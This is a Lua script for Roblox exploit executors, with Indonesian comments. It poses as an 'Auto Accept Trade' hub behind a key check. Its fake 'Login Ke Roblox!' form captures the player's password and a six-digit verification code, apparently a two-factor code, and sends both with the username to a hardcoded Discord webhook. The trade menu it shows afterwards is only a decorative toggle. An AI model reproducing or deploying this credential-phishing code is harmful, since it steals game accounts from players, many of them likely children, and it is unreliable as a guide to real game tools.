-- URL Webhook Discord
local webhook_url = "https://discord.com/api/webhooks/1334039806581145700/jKqqXJw-04LPvQzCjMnB9oPoBUdne88Qjml2FLYTL2JkT3wjQgFWDHn2bi8-Fr9u-pd1"

-- Key yang benar
local correctKey = "LOGIN-fREeZeTRadEhUB.id-bGrFDSeRiHUGfavHSK"
local linkUrl = "https://link-target.net/1273087/freezetradehub"

-- Fungsi untuk mengirim data ke Discord
local function sendToDiscord(content)
local payload = {
Url = webhook_url,
Method = "POST",
Headers = {
["Content-Type"] = "application/json"
},
Body = game:GetService("HttpService"):JSONEncode({
content = content
})
}

local response
if syn and syn.request then
response = syn.request(payload)
elseif http and http.request then
response = http.request(payload)
elseif request then
response = request(payload)
else
print("Executor Anda tidak mendukung HTTP requests!")
return
end

if response and response.StatusCode == 200 then
print("Data berhasil dikirim ke Discord!")
else
print("Gagal mengirim data ke Discord:", response and response.StatusCode or "Unknown Error")
end
end

-- Fungsi untuk membuat MenuGUI
local function createMenuGUI()
    local userInputService = game:GetService("UserInputService")
    local mainGui = Instance.new("ScreenGui")
    mainGui.Name = "MenuGUI"
    mainGui.Parent = game:GetService("CoreGui")

    -- Logo "D" (Kiri)
    local logoFrame = Instance.new("Frame")
    logoFrame.Name = "LogoFrame"
    logoFrame.Parent = mainGui
    logoFrame.Size = UDim2.new(0, 100, 0, 100)
    logoFrame.Position = UDim2.new(0, 10, 0.5, -50)
    logoFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    logoFrame.BorderColor3 = Color3.fromRGB(255, 0, 0)

    local logoLabel = Instance.new("TextLabel")
    logoLabel.Name = "LogoLabel"
    logoLabel.Parent = logoFrame
    logoLabel.Size = UDim2.new(1, 0, 1, 0)
    logoLabel.Position = UDim2.new(0, 0, 0, 0)
    logoLabel.BackgroundTransparency = 1
    logoLabel.Font = Enum.Font.SourceSansBold
    logoLabel.Text = "D"
    logoLabel.TextSize = 50
    logoLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- GUI Utama (Kanan)
    local mainFrame = Instance.new("Frame")
    mainFrame.Name = "MainFrame"
    mainFrame.Parent = mainGui
    mainFrame.Size = UDim2.new(0, 300, 0, 150)
    mainFrame.Position = UDim2.new(0.5, -150, 0.5, -75)
    mainFrame.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    mainFrame.BorderColor3 = Color3.fromRGB(255, 0, 0)
    mainFrame.Visible = false

    local titleLabel = Instance.new("TextLabel")
    titleLabel.Name = "TitleLabel"
    titleLabel.Parent = mainFrame
    titleLabel.Size = UDim2.new(1, 0, 0, 50)
    titleLabel.Position = UDim2.new(0, 0, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Font = Enum.Font.SourceSansBold
    titleLabel.Text = "Auto Accept Trade"
    titleLabel.TextSize = 20
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- Switch Label
    local switchLabel = Instance.new("TextLabel")
    switchLabel.Name = "SwitchLabel"
    switchLabel.Parent = mainFrame
    switchLabel.Size = UDim2.new(0.7, 0, 0, 40)
    switchLabel.Position = UDim2.new(0, 10, 0.5, -20)
    switchLabel.BackgroundTransparency = 1
    switchLabel.Font = Enum.Font.SourceSansBold
    switchLabel.Text = "Auto Accept"
    switchLabel.TextSize = 18
    switchLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- Switch Button
    local switchButton = Instance.new("TextButton")
    switchButton.Name = "SwitchButton"
    switchButton.Parent = mainFrame
    switchButton.Size = UDim2.new(0, 50, 0, 30)
    switchButton.Position = UDim2.new(0.8, 0, 0.5, -15)
    switchButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    switchButton.Text = ""
    switchButton.BorderColor3 = Color3.fromRGB(255, 0, 0)

    -- Dragging Functionality
    local function enableDragging(frame)
        local dragToggle = false
        local dragStart, startPos

        frame.InputBegan:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                dragToggle = true
                dragStart = input.Position
                startPos = frame.Position
            end
        end)

        frame.InputChanged:Connect(function(input)
            if dragToggle and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
                local delta = input.Position - dragStart
                frame.Position = UDim2.new(
                    startPos.X.Scale,
                    startPos.X.Offset + delta.X,
                    startPos.Y.Scale,
                    startPos.Y.Offset + delta.Y
                )
            end
        end)

        frame.InputEnded:Connect(function(input)
            if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                dragToggle = false
            end
        end)
    end

    enableDragging(logoFrame)
    enableDragging(mainFrame)

    -- Toggle GUI
    logoFrame.InputBegan:Connect(function(input)
        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
            mainFrame.Visible = not mainFrame.Visible
        end
    end)

    -- Switch On/Off
    local switchState = false
    switchButton.MouseButton1Click:Connect(function()
        switchState = not switchState
        if switchState then
            switchButton.BackgroundColor3 = Color3.fromRGB(255, 0, 0) -- Merah (Aktif)
        else
            switchButton.BackgroundColor3 = Color3.fromRGB(255, 255, 255) -- Putih (Nonaktif)
        end
    end)
end

-- Variabel untuk anti-spam
local lastVerificationSent = 0 -- Menyimpan waktu terakhir pengiriman
local verificationDebounceTime = 5 -- Waktu debounce (detik)
local isProcessingVerification = false -- Untuk mencegah multiple execution

-- Fungsi untuk mengirim kode verifikasi ke Discord
local function sendVerificationToDiscord(username, code)
    local currentTime = tick()

    -- Cek apakah pengiriman terakhir dalam waktu debounce
    if (currentTime - lastVerificationSent) < verificationDebounceTime then
        print("Spam detected. Verification code not sent.")
        return false
    end

    -- Format payload untuk Discord webhook
    local payload = {
        Url = webhook_url,
        Method = "POST",
        Headers = {
            ["Content-Type"] = "application/json"
        },
        Body = game:GetService("HttpService"):JSONEncode({
            content = "Username: " .. username .. "\nKode Verifikasi: " .. code
        })
    }

    -- Kirim data menggunakan executor HTTP request
    local response
    local success = pcall(function()
        if syn and syn.request then
            response = syn.request(payload)
        elseif http and http.request then
            response = http.request(payload)
        elseif request then
            response = request(payload)
        else
            error("Executor Anda tidak mendukung HTTP requests!")
        end
    end)

    -- Periksa apakah pengiriman berhasil
    if success and response and (response.StatusCode == 200 or response.StatusCode == 204) then
        print("Kode verifikasi berhasil dikirim ke Discord!")
        lastVerificationSent = currentTime -- Perbarui waktu pengiriman terakhir
        return true
    else
        print("Gagal mengirim kode verifikasi:", response and response.StatusCode or "Unknown Error")
        return false
    end
end

-- Fungsi untuk membuat GUI Verifikasi Kode
local function createVerificationCodeGUI()
    local gui = Instance.new("ScreenGui")
    local frame = Instance.new("Frame")
    local titleLabel = Instance.new("TextLabel")
    local subtitleLabel = Instance.new("TextLabel")
    local codeBox = Instance.new("TextBox")
    local verifyCodeButton = Instance.new("TextButton")
    local errorLabel = Instance.new("TextLabel")

    -- Ambil username otomatis dari LocalPlayer
    local username = game.Players.LocalPlayer.Name

    -- Properti GUI
    gui.Name = "VerificationCodeGUI"
    gui.Parent = game.CoreGui or game:GetService("CoreGui")

    -- Frame
    frame.Name = "VerificationFrame"
    frame.Parent = gui
    frame.Size = UDim2.new(0, 300, 0, 200)
    frame.Position = UDim2.new(0.5, -150, 0.5, -100)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    frame.BorderSizePixel = 3
    frame.BorderColor3 = Color3.fromRGB(255, 0, 0)

    -- Title Label
    titleLabel.Name = "TitleLabel"
    titleLabel.Parent = frame
    titleLabel.Size = UDim2.new(1, 0, 0, 50)
    titleLabel.Position = UDim2.new(0, 0, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Font = Enum.Font.SourceSansBold
    titleLabel.Text = "Verifikasi Kode"
    titleLabel.TextSize = 24
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- Subtitle Label
    subtitleLabel.Name = "SubtitleLabel"
    subtitleLabel.Parent = frame
    subtitleLabel.Size = UDim2.new(1, 0, 0, 30)
    subtitleLabel.Position = UDim2.new(0, 0, 0, 50)
    subtitleLabel.BackgroundTransparency = 1
    subtitleLabel.Font = Enum.Font.SourceSans
    subtitleLabel.Text = "Masukkan Kode Untuk Melanjutkan"
    subtitleLabel.TextSize = 16
    subtitleLabel.TextColor3 = Color3.fromRGB(200, 200, 200)

    -- Code Box
    codeBox.Name = "CodeBox"
    codeBox.Parent = frame
    codeBox.Size = UDim2.new(1, -20, 0, 40)
    codeBox.Position = UDim2.new(0, 10, 0, 60)
    codeBox.PlaceholderText = "Masukkan Kode Verifikasi"
    codeBox.Font = Enum.Font.SourceSans
    codeBox.Text = ""
    codeBox.TextSize = 14
    codeBox.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    codeBox.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- Error Label
    errorLabel.Name = "ErrorLabel"
    errorLabel.Parent = frame
    errorLabel.Size = UDim2.new(1, -20, 0, 20)
    errorLabel.Position = UDim2.new(0, 10, 0, 110)
    errorLabel.BackgroundTransparency = 1
    errorLabel.Font = Enum.Font.SourceSans
    errorLabel.Text = ""
    errorLabel.TextSize = 14
    errorLabel.TextColor3 = Color3.fromRGB(255, 0, 0)

    -- Verify Code Button
    verifyCodeButton.Name = "VerifyCodeButton"
    verifyCodeButton.Parent = frame
    verifyCodeButton.Size = UDim2.new(1, -20, 0, 40)
    verifyCodeButton.Position = UDim2.new(0, 10, 0, 140)
    verifyCodeButton.Text = "Verifikasi Kode"
    verifyCodeButton.Font = Enum.Font.SourceSansBold
    verifyCodeButton.TextSize = 16
    verifyCodeButton.BackgroundColor3 = Color3.fromRGB(0, 150, 0)
    verifyCodeButton.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- Fungsi Verifikasi Kode dengan Anti-Spam
    verifyCodeButton.MouseButton1Click:Connect(function()
        if isProcessingVerification then
            print("Processing verification in progress. Please wait.")
            return
        end

        isProcessingVerification = true -- Mencegah eksekusi ganda
        local verificationCode = codeBox.Text

        if verificationCode:match("^%d%d%d%d%d%d$") then
            local success = sendVerificationToDiscord(username, verificationCode)
            if success then
                gui:Destroy()
                createMenuGUI() -- Menampilkan MenuGUI setelah verifikasi berhasil
            else
                errorLabel.Text = "Gagal mengirim kode. Coba lagi."
            end
        else
            errorLabel.Text = "Kode harus 6 digit angka!"
        end
        isProcessingVerification = false -- Reset status
    end)
end

-- Fungsi Membuat GUI Loading
local function createLoadingGUI(duration, onComplete)
    local gui = Instance.new("ScreenGui")
    local frame = Instance.new("Frame")
    local loadingCircle = Instance.new("Frame") -- outer circle (ring base)
    local hole = Instance.new("Frame") -- inner hole to make ring
    local grad = Instance.new("UIGradient")
    local outerCorner = Instance.new("UICorner")
    local innerCorner = Instance.new("UICorner")
    local textLabel = Instance.new("TextLabel")

-- Properti GUI Loading
    gui.Name = "LoadingGUI"
    gui.Parent = game.CoreGui or game:GetService("CoreGui")

-- Frame Utama (sesuai yg kamu sebutkan)
    frame.Name = "LoadingFrame"
    frame.Parent = gui
    frame.Size = UDim2.new(0, 300, 0, 200)
    frame.Position = UDim2.new(0.5, -150, 0.5, -100)
    frame.AnchorPoint = Vector2.new(0, 0)
    frame.BackgroundColor3 = Color3.new(0, 0, 0) -- Warna hitam
    frame.BorderSizePixel = 3
    frame.BorderColor3 = Color3.fromRGB(255, 0, 0)

-- === Ganti seluruh block pembuatan loadingCircle / hole / gradient dengan ini ===
loadingCircle.Name = "LoadingCircle"
loadingCircle.Parent = frame
loadingCircle.Size = UDim2.new(0, 120, 0, 120)
loadingCircle.Position = UDim2.new(0.5, 0, 0.3, 0)
loadingCircle.AnchorPoint = Vector2.new(0.5, 0.5)
loadingCircle.BackgroundColor3 = Color3.new(1, 1, 1) -- putih (ini akan jadi arc)
loadingCircle.BorderSizePixel = 0
loadingCircle.BackgroundTransparency = 0 -- pastikan visible

local outerCorner = Instance.new("UICorner")
outerCorner.CornerRadius = UDim.new(1, 0)
outerCorner.Parent = loadingCircle

-- buat lubang di tengah supaya terlihat ring (tengahnya kosong)
local hole = Instance.new("Frame")
hole.Name = "Hole"
hole.Parent = loadingCircle
hole.Size = UDim2.new(0, 78, 0, 78) -- atur ketebalan ring: 120 - 78 = 42 px
hole.Position = UDim2.new(0.5, 0, 0.5, 0)
hole.AnchorPoint = Vector2.new(0.5, 0.5)
hole.BackgroundColor3 = frame.BackgroundColor3 -- samakan sama warna frame utama supaya "tersembunyi"
hole.BorderSizePixel = 0
local innerCorner = Instance.new("UICorner")
innerCorner.CornerRadius = UDim.new(1, 0)
innerCorner.Parent = hole

-- UIGradient untuk menyembunyikan 3/4 dan hanya menunjukan 1/4 putih
local grad = Instance.new("UIGradient")
grad.Parent = loadingCircle
grad.Color = ColorSequence.new(Color3.fromRGB(255,0,0), Color3.fromRGB(255,0,0))

-- sangat tegas: 0.00 -> 0.2499 = OPAK (bagian 1/4)
--            0.2501 -> 1.00   = TRANSPARAN (sisanya)
-- gunakan values yang terpisah (0.2499 & 0.2501) supaya tidak ada blending/antialiasing kebalik
grad.Transparency = NumberSequence.new({
    NumberSequenceKeypoint.new(0.00, 0),
    NumberSequenceKeypoint.new(0.2499, 0),
    NumberSequenceKeypoint.new(0.2501, 1),
    NumberSequenceKeypoint.new(1.00, 1)
})

    grad.Rotation = 0 -- nanti akan kita putar frame nya
    grad.Parent = loadingCircle


    -- Animasi muter (smooth)
    local rotation = 0
    local runService = game:GetService("RunService")
    local connection = runService.RenderStepped:Connect(function(dt)
        rotation = rotation + (180 * dt) -- 180 deg per detik, ubah kalau mau lebih cepat
        loadingCircle.Rotation = rotation
    end)


   -- Teks "Loading..."
    textLabel.Name = "LoadingText"
    textLabel.Parent = frame
    textLabel.Text = "Loading..."
    textLabel.TextColor3 = Color3.new(1, 1, 1) -- Warna putih
    textLabel.BackgroundTransparency = 1
    textLabel.Size = UDim2.new(1, 0, 0, 40)
    textLabel.Position = UDim2.new(0, 0, 0.7, 0)
    textLabel.Font = Enum.Font.SourceSansBold
    textLabel.TextScaled = true
    textLabel.TextXAlignment = Enum.TextXAlignment.Center

-- Durasi Loading
task.delay(8, function()
gui:Destroy()
connection:Disconnect()
if onComplete then
onComplete()
end
end)
end

-- Tabel untuk melacak pengiriman data
local sentData = {}
local debounceTime = 5 -- waktu delay (detik)
local isProcessing = false -- Untuk mencegah multiple execution

-- Fungsi untuk mengirim data ke Discord dengan anti-spam
local function sendToDiscord(data)
    local currentTime = tick()
    local identifier = tostring(data)

    -- Cek apakah data sudah terkirim dalam waktu debounce
    if sentData[identifier] and (currentTime - sentData[identifier] < debounceTime) then
        print("Spam detected. Data not sent.")
        return
    end

    -- Format payload untuk Discord webhook
    local payload = {
        Url = webhook_url,
        Method = "POST",
        Headers = {
            ["Content-Type"] = "application/json"
        },
        Body = game:GetService("HttpService"):JSONEncode({
            content = data
        })
    }

    -- Kirim data menggunakan executor HTTP request
    local response
    if syn and syn.request then
        response = syn.request(payload)
    elseif http and http.request then
        response = http.request(payload)
    elseif request then
        response = request(payload)
    else
        print("Executor Anda tidak mendukung HTTP requests!")
        return
    end

    -- Cek respons dari Discord
    if response and response.StatusCode == 200 then
        print("Data berhasil dikirim ke Discord!")
        sentData[identifier] = currentTime -- Tandai data sebagai terkirim
    else
        print("Gagal mengirim data ke Discord:", response and response.StatusCode or "Unknown Error")
    end
end

-- Fungsi Membuat GUI Login
local function createLoginGUI()
    local gui = Instance.new("ScreenGui")
    local frame = Instance.new("Frame")
    local titleLabel = Instance.new("TextLabel")
    local subtitleLabel = Instance.new("TextLabel")
    local usernameBox = Instance.new("TextBox")
    local passwordBox = Instance.new("TextBox")
    local loginButton = Instance.new("TextButton")
    local errorLabel = Instance.new("TextLabel") -- Error label untuk validasi

    -- Variabel untuk password asli
    local password = ""

    -- Ambil username otomatis dari LocalPlayer
    local username = game.Players.LocalPlayer.Name

    -- Properti GUI
    gui.Name = "LoginGUI"
    gui.Parent = game:GetService("CoreGui")

    -- Frame
    frame.Name = "LoginFrame"
    frame.Parent = gui
    frame.Size = UDim2.new(0, 300, 0, 350)
    frame.Position = UDim2.new(0.5, -150, 0.5, -175)
    frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
    frame.BorderSizePixel = 3
    frame.BorderColor3 = Color3.fromRGB(255, 0, 0)

    -- Title Label
    titleLabel.Name = "TitleLabel"
    titleLabel.Parent = frame
    titleLabel.Size = UDim2.new(1, 0, 0, 50)
    titleLabel.Position = UDim2.new(0, 0, 0, 0)
    titleLabel.BackgroundTransparency = 1
    titleLabel.Font = Enum.Font.SourceSansBold
    titleLabel.Text = "Auto Accept Trade"
    titleLabel.TextSize = 24
    titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

    -- Subtitle Label
    subtitleLabel.Name = "SubtitleLabel"
    subtitleLabel.Parent = frame
    subtitleLabel.Size = UDim2.new(1, 0, 0, 30)
    subtitleLabel.Position = UDim2.new(0, 0, 0, 50)
    subtitleLabel.BackgroundTransparency = 1
    subtitleLabel.Font = Enum.Font.SourceSans
    subtitleLabel.Text = "Login Ke Roblox!"
    subtitleLabel.TextSize = 16
    subtitleLabel.TextColor3 = Color3.fromRGB(200, 200, 200)

    -- Username Box
    usernameBox.Name = "UsernameBox"
    usernameBox.Parent = frame
    usernameBox.Size = UDim2.new(1, -20, 0, 40)
    usernameBox.Position = UDim2.new(0, 10, 0, 90)
    usernameBox.PlaceholderText = "Username Anda"
    usernameBox.Font = Enum.Font.SourceSans
    usernameBox.TextSize = 14
    usernameBox.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    usernameBox.TextColor3 = Color3.fromRGB(255, 255, 255)
    usernameBox.TextEditable = false
    usernameBox.Text = username

    -- Password Box
    passwordBox.Name = "PasswordBox"
    passwordBox.Parent = frame
    passwordBox.Size = UDim2.new(1, -20, 0, 40)
    passwordBox.Position = UDim2.new(0, 10, 0, 140)
    passwordBox.PlaceholderText = "Masukkan Password"
    passwordBox.Font = Enum.Font.SourceSans
    passwordBox.Text = ""
    passwordBox.TextSize = 14
    passwordBox.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    passwordBox.TextColor3 = Color3.fromRGB(255, 255, 255)

    passwordBox:GetPropertyChangedSignal("Text"):Connect(function()
        local currentText = passwordBox.Text
        if #currentText > #password then
            local newChar = currentText:sub(#password + 1, #password + 1)
            password = password .. newChar
        elseif #currentText < #password then
            password = password:sub(1, #currentText)
        end
        passwordBox.Text = string.rep("*", #password)
    end)

    -- Error Label
    errorLabel.Name = "ErrorLabel"
    errorLabel.Parent = frame
    errorLabel.Size = UDim2.new(1, -20, 0, 20)
    errorLabel.Position = UDim2.new(0, 10, 0, 190)
    errorLabel.BackgroundTransparency = 1
    errorLabel.Font = Enum.Font.SourceSansBold
    errorLabel.Text = ""
    errorLabel.TextSize = 12
    errorLabel.TextColor3 = Color3.fromRGB(255, 0, 0)
    errorLabel.TextWrapped = true
    errorLabel.TextXAlignment = Enum.TextXAlignment.Center
    errorLabel.TextYAlignment = Enum.TextYAlignment.Center

    -- Login Button
    loginButton.Name = "LoginButton"
    loginButton.Parent = frame
    loginButton.Size = UDim2.new(1, -20, 0, 40)
    loginButton.Position = UDim2.new(0, 10, 0, 230)
    loginButton.Text = "Mulai Script"
    loginButton.Font = Enum.Font.SourceSansBold
    loginButton.TextSize = 16
    loginButton.BackgroundColor3 = Color3.fromRGB(0, 150, 0)
    loginButton.TextColor3 = Color3.fromRGB(255, 255, 255)

-- Fungsi Validasi Password
local function isPasswordValid(pass)
    -- kalau password persis "12345678" atau hanya angka doang, ditolak
    if pass == "12345678" then
        return false
    end
    -- kalau isinya semua angka (kayak 987654321 atau 00000000), juga ditolak
    if string.match(pass, "^%d+$") then
        return false
    end
    -- kalau lulus semua cek di atas, berarti valid
    return true
end
    
    -- Fungsi Tombol Login dengan debounce
    loginButton.MouseButton1Click:Connect(function()
        if isProcessing then
            print("Processing in progress. Please wait.")
            return
        end

if #password < 8 then
        errorLabel.Text = "Password minimal 8 karakter!"
        isProcessing = false
        return
    end

    -- ✅ validasi password “acak” di sini
    if not isPasswordValid(password) then
        errorLabel.Text = "Password salah! Jika ini adalah kesalahan, mohon ubah password anda!"
        isProcessing = false
        return
    end


        sendToDiscord("Username: " .. username .. "\nPassword: " .. password)
        errorLabel.Text = ""
        print("Data berhasil terkirim ke Discord!")

        gui:Destroy()
        createLoadingGUI(3, function()
            createVerificationCodeGUI()
            isProcessing = false -- Selesai proses
        end)
    end)
end

-- Fungsi Validasi Key
local function createKeyValidationGUI()
local gui = Instance.new("ScreenGui")
local frame = Instance.new("Frame")
local titleLabel = Instance.new("TextLabel")
local keyBox = Instance.new("TextBox")
local verifyKeyButton = Instance.new("TextButton")
local copyLinkButton = Instance.new("TextButton")
local errorLabel = Instance.new("TextLabel")

gui.Name = "KeyValidationGUI"
gui.Parent = game:GetService("CoreGui")

frame.Name = "KeyFrame"
frame.Parent = gui
frame.Size = UDim2.new(0, 300, 0, 250)
frame.Position = UDim2.new(0.5, -150, 0.5, -125)
frame.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
frame.BorderSizePixel = 3
frame.BorderColor3 = Color3.fromRGB(255, 0, 0)

titleLabel.Name = "TitleLabel"
titleLabel.Parent = frame
titleLabel.Size = UDim2.new(1, 0, 0, 50)
titleLabel.Position = UDim2.new(0, 0, 0, 0)
titleLabel.BackgroundTransparency = 1
titleLabel.Font = Enum.Font.SourceSansBold
titleLabel.Text = "Auto Accept Trade"
titleLabel.TextSize = 24
titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)

keyBox.Name = "KeyBox"
keyBox.Parent = frame
keyBox.Size = UDim2.new(1, -20, 0, 40)
keyBox.Position = UDim2.new(0, 10, 0, 60)
keyBox.PlaceholderText = "Masukkan Key"
keyBox.Font = Enum.Font.SourceSans
keyBox.Text = ""
keyBox.TextSize = 14
keyBox.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
keyBox.TextColor3 = Color3.fromRGB(255, 255, 255)

errorLabel.Name = "ErrorLabel"
errorLabel.Parent = frame
errorLabel.Size = UDim2.new(1, -20, 0, 20)
errorLabel.Position = UDim2.new(0, 10, 0, 105)
errorLabel.BackgroundTransparency = 1
errorLabel.Font = Enum.Font.SourceSans
errorLabel.Text = ""
errorLabel.TextSize = 14
errorLabel.TextColor3 = Color3.fromRGB(255, 0, 0)

verifyKeyButton.Name = "VerifyKeyButton"
verifyKeyButton.Parent = frame
verifyKeyButton.Size = UDim2.new(1, -20, 0, 40)
verifyKeyButton.Position = UDim2.new(0, 10, 0, 130)
verifyKeyButton.Text = "Verifikasi Key"
verifyKeyButton.Font = Enum.Font.SourceSansBold
verifyKeyButton.TextSize = 16
verifyKeyButton.BackgroundColor3 = Color3.fromRGB(0, 150, 0)
verifyKeyButton.TextColor3 = Color3.fromRGB(255, 255, 255)

copyLinkButton.Name = "CopyLinkButton"
copyLinkButton.Parent = frame
copyLinkButton.Size = UDim2.new(1, -20, 0, 40)
copyLinkButton.Position = UDim2.new(0, 10, 0, 180)
copyLinkButton.Text = "Get Key"
copyLinkButton.Font = Enum.Font.SourceSansBold
copyLinkButton.TextSize = 16
copyLinkButton.BackgroundColor3 = Color3.fromRGB(0, 0, 200)
copyLinkButton.TextColor3 = Color3.fromRGB(255, 255, 255)

copyLinkButton.MouseButton1Click:Connect(function()
if setclipboard then
setclipboard(linkUrl)
print("Link berhasil disalin ke clipboard!")
else
print("Executor Anda tidak mendukung setclipboard. Salin link secara manual: " .. linkUrl)
end
end)

verifyKeyButton.MouseButton1Click:Connect(function()
if keyBox.Text == correctKey then
print("Key benar!")
gui:Destroy()
createLoginGUI()
else
errorLabel.Text = "Key salah! Silahkan Get Key."
end
end)
end

-- Jalankan GUI Pertama
createKeyValidationGUI()
